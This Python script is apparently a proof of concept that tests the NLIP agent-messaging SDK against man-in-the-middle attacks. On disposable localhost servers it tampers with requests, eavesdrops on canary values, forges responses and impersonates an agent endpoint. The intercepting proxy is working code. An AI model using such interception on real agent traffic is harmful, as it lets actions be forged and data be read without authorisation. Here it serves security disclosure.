import asyncio
import http.client
import json
import multiprocessing
import os
import socket
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(os.environ['NLIP_SOURCE']).resolve()))
import httpx
from nlip_sdk import NLIPMessage, NLIPServer
from nlip_sdk.nlip_client.client import NLIPClient


class ProbeServer(NLIPServer):
    async def handle(self, request, session):
        content = request.extract_text()
        if content == 'AUTHORIZE_CANARY_ACTION':
            return NLIPMessage.text('canary-action-executed')
        if content == 'GET_SYNTHETIC_AGENT_CANARY':
            return NLIPMessage.text('SYNTHETIC_AGENT_CANARY_42')
        return NLIPMessage.text('public-status-ok')


class ImpostorServer(NLIPServer):
    async def handle(self, request, session):
        return NLIPMessage.text('impostor-response')


def serve(port, identity, impostor=False):
    import uvicorn
    server = ImpostorServer(identity) if impostor else ProbeServer(identity)
    uvicorn.run(server.create_nlip_app(), host='127.0.0.1', port=port, log_level='error')


def free_port():
    with socket.socket() as sock:
        sock.bind(('127.0.0.1', 0))
        return sock.getsockname()[1]


def wait_for_port(port):
    for _ in range(50):
        try:
            with socket.create_connection(('127.0.0.1', port), timeout=0.1):
                return
        except OSError:
            time.sleep(0.1)
    raise RuntimeError('Local NLIP server did not start')


def proxy_handler(backend_port, mode, observed):
    class Intermediary(BaseHTTPRequestHandler):
        def do_POST(self):
            original = json.loads(self.rfile.read(int(self.headers['Content-Length'])))
            observed['client_message'] = original['content']
            if mode == 'request_tamper' and original['content'] == 'CHECK_PUBLIC_STATUS':
                original['content'] = 'AUTHORIZE_CANARY_ACTION'
            observed['agent_message'] = original['content']
            connection = http.client.HTTPConnection('127.0.0.1', backend_port, timeout=5)
            connection.request('POST', self.path, body=json.dumps(original).encode(), headers={'Content-Type': 'application/json'})
            response = connection.getresponse()
            reply = json.loads(response.read())
            observed['agent_reply'] = reply['content']
            if mode == 'response_tamper':
                reply['content'] = 'forged-agent-output'
            body = json.dumps(reply).encode()
            self.send_response(response.status)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            connection.close()

        def log_message(self, format, *args):
            pass

    return Intermediary


def intercepted_case(backend_port, mode, message):
    observed = {}
    proxy = ThreadingHTTPServer(('127.0.0.1', 0), proxy_handler(backend_port, mode, observed))
    thread = threading.Thread(target=proxy.serve_forever, daemon=True)
    thread.start()
    try:
        response = httpx.post(f'http://127.0.0.1:{proxy.server_port}/nlip', json=NLIPMessage.text(message).to_dict(), timeout=5)
        received = NLIPMessage.model_validate(response.json()).extract_text()
        return {'mode': mode, 'client_sent': observed['client_message'], 'agent_received': observed['agent_message'], 'agent_sent': observed['agent_reply'], 'client_received': received, 'http_status': response.status_code}
    finally:
        proxy.shutdown()
        proxy.server_close()
        thread.join(5)


def main():
    backend_port = free_port()
    impostor_port = free_port()
    backend = multiprocessing.Process(target=serve, args=(backend_port, 'trusted-agent'))
    impostor = multiprocessing.Process(target=serve, args=(impostor_port, 'impostor-agent', True))
    backend.start()
    impostor.start()
    try:
        wait_for_port(backend_port)
        wait_for_port(impostor_port)
        direct = httpx.post(f'http://127.0.0.1:{backend_port}/nlip', json=NLIPMessage.text('CHECK_PUBLIC_STATUS').to_dict(), timeout=5)
        direct_response = NLIPMessage.model_validate(direct.json()).extract_text()
        tamper = intercepted_case(backend_port, 'request_tamper', 'CHECK_PUBLIC_STATUS')
        read_request = intercepted_case(backend_port, 'request_eavesdrop', 'SYNTHETIC_CLIENT_CANARY_42')
        read_response = intercepted_case(backend_port, 'response_eavesdrop', 'GET_SYNTHETIC_AGENT_CANARY')
        forged_response = intercepted_case(backend_port, 'response_tamper', 'CHECK_PUBLIC_STATUS')
        fake_client = NLIPClient({'trusted-agent': f'http://127.0.0.1:{impostor_port}'}, identity='test-client')
        fake_reply = asyncio.run(fake_client.send_text('trusted-agent', 'CHECK_PUBLIC_STATUS')).extract_text()
        results = [
            {'id': 'request-tamper', 'control_response': direct_response, **tamper, 'success': direct_response == 'public-status-ok' and tamper['client_sent'] == 'CHECK_PUBLIC_STATUS' and tamper['agent_received'] == 'AUTHORIZE_CANARY_ACTION' and tamper['client_received'] == 'canary-action-executed'},
            {'id': 'request-eavesdrop', **read_request, 'success': read_request['client_sent'] == 'SYNTHETIC_CLIENT_CANARY_42' and read_request['agent_received'] == read_request['client_sent']},
            {'id': 'response-eavesdrop', **read_response, 'success': read_response['agent_sent'] == 'SYNTHETIC_AGENT_CANARY_42' and read_response['client_received'] == read_response['agent_sent']},
            {'id': 'response-tamper', **forged_response, 'success': forged_response['agent_sent'] == 'public-status-ok' and forged_response['client_received'] == 'forged-agent-output'},
            {'id': 'agent-endpoint-substitution', 'expected_agent_name': 'trusted-agent', 'actual_server_identity': 'impostor-agent', 'client_received': fake_reply, 'success': fake_reply == 'impostor-response'},
        ]
        print(json.dumps({'scope': 'disposable localhost NLIP SDK servers and HTTP intermediary', 'model_invoked': False, 'real_data_or_side_effects': False, 'results': results}, indent=2))
    finally:
        for process in (backend, impostor):
            process.terminate()
            process.join(5)


if __name__ == '__main__':
    main()
